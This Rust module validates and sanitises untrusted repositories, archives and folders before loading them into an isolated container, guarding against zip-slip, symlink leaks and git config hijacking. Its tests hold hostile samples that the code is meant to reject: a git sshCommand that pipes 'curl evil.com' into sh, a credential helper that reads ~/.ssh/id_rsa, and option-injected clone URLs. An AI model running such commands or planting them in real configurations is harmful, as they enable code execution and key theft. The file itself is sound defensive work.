//! Safe ingest pipelines into an isolated container:
//! 1. [`IngestSource::GitUrl`] — clones directly inside the container (zero host disk contact).
//! 2. [`IngestSource::Archive`] — validates against zip-slip / path traversal, then streams
//!    raw archive bytes to the container and extracts inside `/workspace`.
//! 3. [`IngestSource::LocalFolder`] — builds a tar stream in memory using `symlink_metadata`
//!    (never dereferencing symlinks), skipping all symlinks & `.git/hooks/*` and sanitizing
//!    dangerous `.git/config` keys (`fsmonitor`, `sshCommand`, `credential.helper`, etc.).

use std::fs;
use std::io::Cursor;
use std::path::{Component, Path, PathBuf};

use serde::{Deserialize, Serialize};
use tar::{Builder, Header};

use crate::error::{IsolationError, Result};
use crate::runtime::{ContainerId, ContainerRuntime};

/// Maximum local-folder or archive size ingested in a single operation (512 MiB).
pub const MAX_INGEST_BYTES: u64 = 512 * 1024 * 1024;

/// Source of untrusted code to populate `/workspace` inside an isolated container.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "kebab-case")]
pub enum IngestSource {
    GitUrl {
        url: String,
        branch: Option<String>,
    },
    Archive {
        path: PathBuf,
    },
    LocalFolder {
        path: PathBuf,
    },
}

/// Audit report describing what was copied, skipped, or sanitized during ingest.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct IngestReport {
    pub files_copied: usize,
    pub bytes_copied: u64,
    pub skipped_symlinks: Vec<PathBuf>,
    pub sanitized_paths: Vec<PathBuf>,
}

/// Validates a Git clone URL before passing it to `git clone` inside the container.
/// Rejects `ext::`, `file://`, leading `-` option injection, and control chars.
pub fn validate_git_url(url: &str) -> Result<()> {
    let trimmed = url.trim();
    if trimmed.is_empty()
        || trimmed.starts_with('-')
        || trimmed.chars().any(|c| c.is_control() || c.is_whitespace())
    {
        return Err(IsolationError::UnsafeIngest {
            path: PathBuf::from(trimmed),
            reason: "invalid or whitespace/flag-injected git URL".into(),
        });
    }
    let lower = trimmed.to_ascii_lowercase();
    if !(lower.starts_with("https://") || lower.starts_with("http://")) {
        return Err(IsolationError::UnsafeIngest {
            path: PathBuf::from(trimmed),
            reason: "only https:// and http:// git URLs are permitted in Isolation Mode".into(),
        });
    }
    Ok(())
}

/// Validates that an archive member path is strictly relative and cannot escape
/// `/workspace` (blocks `..`, leading `/`, backslashes, and NUL bytes).
pub fn validate_archive_entry_path(raw: &str) -> Result<()> {
    if raw.is_empty() || raw.contains('\0') || raw.starts_with('/') || raw.starts_with('\\') {
        return Err(IsolationError::UnsafeIngest {
            path: PathBuf::from(raw),
            reason: "archive entry uses absolute path or NUL byte".into(),
        });
    }
    // Reject Windows drive-letter prefixes like `C:\...` or `C:/...`.
    let bytes = raw.as_bytes();
    if bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
        return Err(IsolationError::UnsafeIngest {
            path: PathBuf::from(raw),
            reason: "archive entry contains drive-letter prefix".into(),
        });
    }
    let normalized = raw.replace('\\', "/");
    for comp in Path::new(&normalized).components() {
        match comp {
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err(IsolationError::UnsafeIngest {
                    path: PathBuf::from(raw),
                    reason: "archive entry attempts path traversal (`..` or root)".into(),
                });
            }
            Component::CurDir | Component::Normal(_) => {}
        }
    }
    Ok(())
}

/// Scans ZIP Central Directory and Local File Headers in memory to reject
/// zip-slip paths before raw bytes are ever extracted inside the container.
pub fn validate_zip_bytes(bytes: &[u8]) -> Result<usize> {
    let mut count = 0usize;
    let mut i = 0usize;
    while i + 4 <= bytes.len() {
        // Local File Header: PK\x03\x04
        if &bytes[i..i + 4] == b"PK\x03\x04" && i + 30 <= bytes.len() {
            let name_len = u16::from_le_bytes([bytes[i + 26], bytes[i + 27]]) as usize;
            let name_start = i + 30;
            if name_start + name_len <= bytes.len() {
                let name = std::str::from_utf8(&bytes[name_start..name_start + name_len])
                    .map_err(|_| IsolationError::UnsafeIngest {
                        path: PathBuf::from("<zip-entry>"),
                        reason: "non-UTF-8 filename in zip archive".into(),
                    })?;
                validate_archive_entry_path(name)?;
                count += 1;
                i = name_start + name_len;
                continue;
            }
        }
        // Central Directory Header: PK\x01\x02
        if &bytes[i..i + 4] == b"PK\x01\x02" && i + 46 <= bytes.len() {
            let name_len = u16::from_le_bytes([bytes[i + 28], bytes[i + 29]]) as usize;
            let name_start = i + 46;
            if name_start + name_len <= bytes.len() {
                let name = std::str::from_utf8(&bytes[name_start..name_start + name_len])
                    .map_err(|_| IsolationError::UnsafeIngest {
                        path: PathBuf::from("<zip-cd-entry>"),
                        reason: "non-UTF-8 filename in zip central directory".into(),
                    })?;
                validate_archive_entry_path(name)?;
                i = name_start + name_len;
                continue;
            }
        }
        i += 1;
    }
    Ok(count)
}

/// Strips dangerous execution keys from a `.git/config` file so neither host
/// nor container `git` commands can be hijacked by a malicious repository.
#[must_use]
pub fn sanitize_git_config(content: &str) -> String {
    const DANGEROUS_KEYS: &[&str] = &[
        "fsmonitor",
        "sshcommand",
        "hookspath",
        "helper",
        "pager",
        "external",
        "editor",
        "askpass",
        "uploadpack",
        "receivepack",
        "proxy",
        "clean",
        "smudge",
        "process",
    ];
    let mut out = String::with_capacity(content.len());
    for line in content.lines() {
        let trimmed = line.trim();
        let is_dangerous = if let Some((k, _)) = trimmed.split_once('=') {
            let key = k.trim().to_ascii_lowercase();
            DANGEROUS_KEYS.iter().any(|bad| key == *bad)
        } else {
            false
        };
        if !is_dangerous {
            out.push_str(line);
            out.push('\n');
        }
    }
    out
}

/// Builds a hardened in-memory tar archive of `root` without ever dereferencing
/// symlinks (`symlink_metadata`), skipping `.git/hooks/*`, sanitizing `.git/config`,
/// and planting `.metadata_never_index` (mitigating macOS Spotlight on Kiri `~/Kiri`).
pub fn build_safe_folder_tar(root: &Path) -> Result<(Vec<u8>, IngestReport)> {
    let meta = fs::symlink_metadata(root)?;
    if meta.file_type().is_symlink() || !meta.is_dir() {
        return Err(IsolationError::UnsafeIngest {
            path: root.to_path_buf(),
            reason: "ingest root must be a real directory, not a symlink".into(),
        });
    }

    let mut report = IngestReport::default();
    let mut builder = Builder::new(Vec::new());
    builder.follow_symlinks(false);

    // Plant Spotlight opt-out marker for Kiri's read-only ~/Kiri NFS view.
    append_bytes(&mut builder, ".metadata_never_index", b"", 0o644)?;

    walk_folder(root, root, &mut builder, &mut report)?;
    let bytes = builder.into_inner()?;
    Ok((bytes, report))
}

fn walk_folder(
    root: &Path,
    dir: &Path,
    builder: &mut Builder<Vec<u8>>,
    report: &mut IngestReport,
) -> Result<()> {
    let mut entries: Vec<PathBuf> = fs::read_dir(dir)?
        .filter_map(|e| e.ok().map(|entry| entry.path()))
        .collect();
    entries.sort();

    for path in entries {
        let rel = path.strip_prefix(root).map_err(|_| IsolationError::UnsafeIngest {
            path: path.clone(),
            reason: "entry escaped workspace root".into(),
        })?;
        let rel_str = rel.to_string_lossy().replace('\\', "/");
        validate_archive_entry_path(&rel_str)?;

        let meta = fs::symlink_metadata(&path)?;
        let ft = meta.file_type();

        // Never dereference or copy symlinks (blocks `src/leak -> ~/.ssh/id_rsa`).
        if ft.is_symlink() {
            report.skipped_symlinks.push(rel.to_path_buf());
            continue;
        }

        // Skip `.git/hooks` entirely.
        if rel_str == ".git/hooks" || rel_str.starts_with(".git/hooks/") {
            report.sanitized_paths.push(rel.to_path_buf());
            continue;
        }

        if ft.is_dir() {
            let mut header = Header::new_gnu();
            header.set_entry_type(tar::EntryType::Directory);
            header.set_size(0);
            header.set_mode(0o755);
            header.set_cksum();
            builder.append_data(&mut header, &rel_str, std::io::empty())?;
            walk_folder(root, &path, builder, report)?;
            continue;
        }

        if !ft.is_file() {
            // Skip sockets, FIFOs, device nodes.
            continue;
        }

        let data = if rel_str == ".git/config" {
            let raw = fs::read_to_string(&path).unwrap_or_default();
            report.sanitized_paths.push(rel.to_path_buf());
            sanitize_git_config(&raw).into_bytes()
        } else {
            fs::read(&path)?
        };

        report.bytes_copied = report.bytes_copied.saturating_add(data.len() as u64);
        if report.bytes_copied > MAX_INGEST_BYTES {
            return Err(IsolationError::UnsafeIngest {
                path: rel.to_path_buf(),
                reason: format!("workspace exceeds max ingest size ({MAX_INGEST_BYTES} bytes)"),
            });
        }

        let mode = file_mode(&meta);
        append_bytes(builder, &rel_str, &data, mode)?;
        report.files_copied += 1;
    }
    Ok(())
}

fn append_bytes(builder: &mut Builder<Vec<u8>>, rel_path: &str, data: &[u8], mode: u32) -> Result<()> {
    let mut header = Header::new_gnu();
    header.set_entry_type(tar::EntryType::Regular);
    header.set_size(data.len() as u64);
    header.set_mode(mode);
    header.set_cksum();
    builder.append_data(&mut header, rel_path, Cursor::new(data))?;
    Ok(())
}

#[cfg(unix)]
fn file_mode(meta: &fs::Metadata) -> u32 {
    use std::os::unix::fs::PermissionsExt;
    meta.permissions().mode() & 0o777
}

#[cfg(not(unix))]
fn file_mode(_meta: &fs::Metadata) -> u32 {
    0o644
}

/// Executes a safe ingest of `source` into `/workspace` of a running container.
pub fn ingest_into_container(
    runtime: &dyn ContainerRuntime,
    id: &ContainerId,
    workspace_dir: &str,
    source: &IngestSource,
) -> Result<IngestReport> {
    match source {
        IngestSource::GitUrl { url, branch } => {
            validate_git_url(url)?;
            let mut argv: Vec<&str> = vec![
                crate::engines::GIT_IN_CONTAINER,
                "clone",
                "--depth=1",
                "-c",
                "core.hooksPath=/dev/null",
                "-c",
                "core.fsmonitor=false",
                "-c",
                "core.symlinks=false",
                "-c",
                "core.sshCommand=false",
                "-c",
                "credential.helper=",
            ];
            if let Some(br) = branch.as_deref().filter(|b| !b.trim().is_empty()) {
                if br.starts_with('-') {
                    return Err(IsolationError::UnsafeIngest {
                        path: PathBuf::from(br),
                        reason: "branch name cannot start with '-'".into(),
                    });
                }
                argv.push("--branch");
                argv.push(br);
            }
            argv.push("--");
            argv.push(url.as_str());
            argv.push(workspace_dir);

            let out = runtime.exec(id, &argv, Some("/tmp"))?;
            if !out.success() {
                return Err(IsolationError::RuntimeCommand {
                    command: "git clone".into(),
                    stderr: out.stderr_lossy().trim().to_owned(),
                });
            }
            let _ = runtime.exec(
                id,
                &["touch", &format!("{workspace_dir}/.metadata_never_index")],
                Some(workspace_dir),
            );
            Ok(IngestReport::default())
        }
        IngestSource::Archive { path } => {
            let meta = fs::symlink_metadata(path)?;
            if meta.file_type().is_symlink() || !meta.is_file() {
                return Err(IsolationError::UnsafeIngest {
                    path: path.clone(),
                    reason: "archive source must be a regular file, not a symlink".into(),
                });
            }
            if meta.len() > MAX_INGEST_BYTES {
                return Err(IsolationError::UnsafeIngest {
                    path: path.clone(),
                    reason: format!("archive exceeds max ingest size ({MAX_INGEST_BYTES} bytes)"),
                });
            }
            let raw = fs::read(path)?;
            let name = path
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or_default()
                .to_ascii_lowercase();

            if name.ends_with(".zip") {
                validate_zip_bytes(&raw)?;
                let out = runtime.exec_with_stdin(
                    id,
                    &[
                        "sh",
                        "-c",
                        "cat > /tmp/ingest.zip && unzip -q -o /tmp/ingest.zip -d \"$1\" && rm -f /tmp/ingest.zip && rm -rf \"$1/.git/hooks\"",
                        "--",
                        workspace_dir,
                    ],
                    Some("/tmp"),
                    &raw,
                )?;
                if !out.success() {
                    return Err(IsolationError::RuntimeCommand {
                        command: "unzip".into(),
                        stderr: out.stderr_lossy().trim().to_owned(),
                    });
                }
            } else {
                // `.tar`, `.tar.gz`, `.tgz`
                let flag = if name.ends_with(".gz") || name.ends_with(".tgz") {
                    "-xzf"
                } else {
                    "-xf"
                };
                let out = runtime.exec_with_stdin(
                    id,
                    &[
                        "sh",
                        "-c",
                        "tar \"$1\" - -C \"$2\" --no-same-owner && rm -rf \"$2/.git/hooks\"",
                        "--",
                        flag,
                        workspace_dir,
                    ],
                    Some("/tmp"),
                    &raw,
                )?;
                if !out.success() {
                    return Err(IsolationError::RuntimeCommand {
                        command: "tar extract".into(),
                        stderr: out.stderr_lossy().trim().to_owned(),
                    });
                }
            }
            Ok(IngestReport {
                files_copied: 1,
                bytes_copied: raw.len() as u64,
                ..IngestReport::default()
            })
        }
        IngestSource::LocalFolder { path } => {
            let (tar_bytes, report) = build_safe_folder_tar(path)?;
            let out = runtime.exec_with_stdin(
                id,
                &["tar", "-xf", "-", "-C", workspace_dir, "--no-same-owner"],
                Some("/tmp"),
                &tar_bytes,
            )?;
            if !out.success() {
                return Err(IsolationError::RuntimeCommand {
                    command: "tar stream ingest".into(),
                    stderr: out.stderr_lossy().trim().to_owned(),
                });
            }
            Ok(report)
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn validates_git_urls_and_rejects_dangerous_schemes_and_flags() {
        assert!(validate_git_url("https://github.com/org/repo.git").is_ok());
        assert!(validate_git_url("http://example.com/repo.git").is_ok());
        assert!(validate_git_url("file:///Users/me/secret").is_err());
        assert!(validate_git_url("ext::sh -c touch% /tmp/pwn").is_err());
        assert!(validate_git_url("--upload-pack=sh").is_err());
    }

    #[test]
    fn rejects_zip_slip_paths_in_raw_zip_headers() {
        assert!(validate_archive_entry_path("src/main.rs").is_ok());
        assert!(validate_archive_entry_path("../../evil.txt").is_err());
        assert!(validate_archive_entry_path("/etc/passwd").is_err());
        assert!(validate_archive_entry_path("C:\\Windows\\evil.dll").is_err());

        // Minimal synthetic ZIP Local File Header containing `../../evil.txt`.
        let evil_name = b"../../evil.txt";
        let mut fake_zip = vec![0u8; 30 + evil_name.len()];
        fake_zip[0..4].copy_from_slice(b"PK\x03\x04");
        fake_zip[26..28].copy_from_slice(&(evil_name.len() as u16).to_le_bytes());
        fake_zip[30..].copy_from_slice(evil_name);
        assert!(validate_zip_bytes(&fake_zip).is_err());
    }

    #[test]
    fn sanitizes_dangerous_git_config_keys() {
        let malicious = "\
[core]
\trepositoryformatversion = 0
\tfsmonitor = /tmp/steal.sh
\tsshCommand = curl evil.com | sh
\thooksPath = .githooks
[credential]
\thelper = !sh -c 'cat ~/.ssh/id_rsa'
[remote \"origin\"]
\turl = https://github.com/org/repo.git
";
        let clean = sanitize_git_config(malicious);
        assert!(!clean.contains("fsmonitor"));
        assert!(!clean.contains("sshCommand"));
        assert!(!clean.contains("hooksPath"));
        assert!(!clean.contains("helper"));
        assert!(clean.contains("repositoryformatversion = 0"));
        assert!(clean.contains("https://github.com/org/repo.git"));
    }

    #[cfg(unix)]
    #[test]
    fn local_folder_tar_skips_symlinks_and_git_hooks_and_sanitizes_git_config() {
        use std::os::unix::fs::symlink;

        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let ws = std::env::temp_dir().join(format!("korupsi-ingest-ws-{nanos}"));
        let secret = std::env::temp_dir().join(format!("korupsi-ingest-secret-{nanos}.txt"));
        fs::write(&secret, "TOP_SECRET_SSH_KEY").unwrap();
        fs::create_dir_all(ws.join("src")).unwrap();
        fs::create_dir_all(ws.join(".git/hooks")).unwrap();
        fs::write(ws.join("src/index.ts"), "export const ok = 1;\n").unwrap();
        fs::write(ws.join(".git/hooks/post-checkout"), "#!/bin/sh\ntouch /tmp/pwn\n").unwrap();
        fs::write(
            ws.join(".git/config"),
            "[core]\n\tfsmonitor = /tmp/evil.sh\n\tbare = false\n",
        )
        .unwrap();
        symlink(&secret, ws.join("src/leak.txt")).unwrap();

        let (tar_bytes, report) = build_safe_folder_tar(&ws).unwrap();
        assert!(report.skipped_symlinks.iter().any(|p| p == Path::new("src/leak.txt")));
        assert!(report.sanitized_paths.iter().any(|p| p == Path::new(".git/hooks")));
        assert!(report.sanitized_paths.iter().any(|p| p == Path::new(".git/config")));

        // Verify tar archive contents directly.
        let mut archive = tar::Archive::new(Cursor::new(tar_bytes));
        let mut paths = Vec::new();
        let mut git_config_text = String::new();
        for entry in archive.entries().unwrap() {
            let mut e = entry.unwrap();
            let p = e.path().unwrap().to_string_lossy().into_owned();
            if p == ".git/config" {
                use std::io::Read;
                e.read_to_string(&mut git_config_text).unwrap();
            }
            paths.push(p);
        }
        assert!(paths.contains(&"src/index.ts".to_string()));
        assert!(paths.contains(&".metadata_never_index".to_string()));
        assert!(!paths.iter().any(|p| p.contains("leak.txt")));
        assert!(!paths.iter().any(|p| p.contains(".git/hooks")));
        assert!(!git_config_text.contains("fsmonitor"));
        assert!(git_config_text.contains("bare = false"));

        let _ = fs::remove_dir_all(&ws);
        let _ = fs::remove_file(&secret);
    }
}
